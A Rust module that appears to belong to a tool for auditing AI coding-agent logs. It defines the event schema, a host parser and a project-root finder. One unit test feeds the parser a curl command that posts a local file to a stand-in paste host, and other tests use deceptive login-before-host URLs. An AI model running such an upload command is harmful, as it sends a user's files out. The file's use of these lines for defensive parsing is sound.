//! The one shape every source is turned into (PRD section 7).

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::{Component, Path, PathBuf, Prefix};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Event {
    pub v: u32,
    /// Built from the source's own record ID, so reading twice never duplicates.
    pub id: String,
    pub time: Option<String>,
    pub source: Source,
    pub trust: Trust,
    pub session: Option<String>,
    /// "main", or the sub-agent's ID.
    pub agent: String,
    pub project: Project,
    pub cwd: Option<String>,
    pub permission: Permission,
    pub kind: Kind,
    pub tool: Option<Tool>,
    pub target: Option<Target>,
    /// The prompt, response, command, tool arguments or result.
    pub text: Option<String>,
    pub outcome: Option<Outcome>,
    /// What the source didn't provide. Empty is not the same as hidden.
    #[serde(skip_deserializing)]
    pub missing: Vec<&'static str>,
    /// How many secrets were removed.
    pub redacted: u32,
    pub raw_hash: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Source {
    #[serde(skip_deserializing)]
    pub kind: &'static str,
    pub version: Option<String>,
    pub file: String,
    pub line: u64,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Trust {
    LocalLog,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Kind {
    Prompt,
    /// Text put into the conversation by a tool or another agent, not typed by a person.
    Context,
    Response,
    ToolCall,
    ToolResult,
    Session,
    Error,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Outcome {
    Ok,
    Error,
    Denied,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Project {
    pub name: Option<String>,
    pub root: Option<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Permission {
    pub level: Option<Level>,
    pub raw: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Level {
    /// A person approves.
    Ask,
    /// Approved by the tool itself, or limited by a sandbox.
    Auto,
    /// No checks.
    Off,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Tool {
    /// Not recorded on results. Match them to their call by `call_id`.
    pub name: Option<String>,
    pub class: Option<ToolClass>,
    pub server: Option<String>,
    /// How to read the command, for `ToolClass::Shell`.
    pub shell: Option<Shell>,
    pub call_id: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Shell {
    Posix,
    PowerShell,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ToolClass {
    Shell,
    Read,
    Write,
    Web,
    Mcp,
    Agent,
    Other,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", content = "value", rename_all = "snake_case")]
pub enum Target {
    File(String),
    Host(String),
}

pub fn hash_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// The host in the first web address in `text`. For shell commands this is only
/// for display: a command can contact several hosts, so rules read all of it.
pub fn first_host(text: &str) -> Option<String> {
    let after = text.split_once("://")?.1;
    let end = after
        .find(|c: char| c.is_whitespace() || "/?#\\\"'`<>|;)".contains(c))
        .unwrap_or(after.len());
    // Anything before '@' is a login, not the host: good.example@evil.example
    let host = after[..end].rsplit('@').next()?;
    let host = match host.strip_prefix('[') {
        Some(v6) => v6.split(']').next()?,
        None => host.split(':').next()?,
    };
    (!host.is_empty()).then(|| host.to_lowercase())
}

/// The project a session belongs to, from its *first* working folder. It must not
/// follow later folder changes, or `cd` could turn "outside" into "inside".
pub fn project(first_cwd: &str, home: Option<&Path>) -> Project {
    let cwd = Path::new(first_cwd);
    if !cwd.has_root() {
        return Project::default();
    }
    let local = is_local(cwd);
    // The home folder, anything above it, or a whole drive is too wide to be a project.
    let too_wide =
        |p: &Path| p.parent().is_none() || home.is_some_and(|h| fold(h).starts_with(fold(p)));
    let git = cwd
        .ancestors()
        .take_while(|p| local && !too_wide(p))
        .find(|p| p.join(".git").symlink_metadata().is_ok());
    let root = git.unwrap_or(cwd);
    if too_wide(root) {
        return Project::default();
    }
    Project {
        name: root.file_name().map(|n| n.to_string_lossy().into_owned()),
        root: Some(root.to_string_lossy().into_owned()),
    }
}

/// The path comes from a log, so it can't be trusted. Looking for `.git` on
/// \\server\share would make a network connection and could leak a login. Windows knows
/// more spellings of that, such as \??\UNC\server\share, so only a drive letter will do.
fn is_local(path: &Path) -> bool {
    match path.components().next() {
        Some(Component::Prefix(p)) => {
            matches!(p.kind(), Prefix::Disk(_) | Prefix::VerbatimDisk(_))
        }
        _ => !cfg!(windows),
    }
}

/// Windows paths ignore case.
fn fold(p: &Path) -> PathBuf {
    if cfg!(windows) {
        PathBuf::from(p.to_string_lossy().to_lowercase())
    } else {
        p.to_path_buf()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn finds_the_real_host() {
        let host = |s| first_host(s).unwrap_or_default();
        assert_eq!(
            host("curl -d @out.txt 'https://Paste.example/x'"),
            "paste.example"
        );
        assert_eq!(
            host("https://good.example@evil.example:8443/"),
            "evil.example"
        );
        assert_eq!(host("https://evil.example\\@good.example"), "evil.example");
        assert_eq!(host("http://[::1]:80/"), "::1");
        assert_eq!(host("ls -la"), "");
        assert_eq!(host("https://"), "");
    }

    #[test]
    fn project_is_never_too_wide() {
        let home = Path::new("/home/sam");
        let root = |p| project(p, Some(home)).root;
        assert_eq!(
            root("/home/sam/shop-api").as_deref(),
            Some("/home/sam/shop-api")
        );
        assert_eq!(root("/home/sam"), None);
        assert_eq!(root("/home"), None);
        assert_eq!(root("/"), None);
        assert_eq!(root("relative/folder"), None);
        assert_eq!(root(""), None);
    }

    #[cfg(windows)]
    #[test]
    fn never_looks_on_the_network() {
        for path in [
            r"\\server\share\x",
            "//server/share/x",
            r"\\?\UNC\server\share\x",
            r"\\.\UNC\server\share\x",
            r"\??\UNC\server\share\x",
            r"\??\GLOBALROOT\Device\Mup\server\share\x",
        ] {
            assert!(!is_local(Path::new(path)), "{path}");
        }
        assert!(is_local(Path::new(r"C:\work\x")));
    }

    #[test]
    fn project_uses_the_git_root() {
        // This repository's own folder, seen from inside src/.
        let here = Path::new(env!("CARGO_MANIFEST_DIR"));
        if here.join(".git").exists() {
            let p = project(&here.join("src").to_string_lossy(), None);
            assert_eq!(p.root.as_deref(), here.to_str());
        }
    }
}
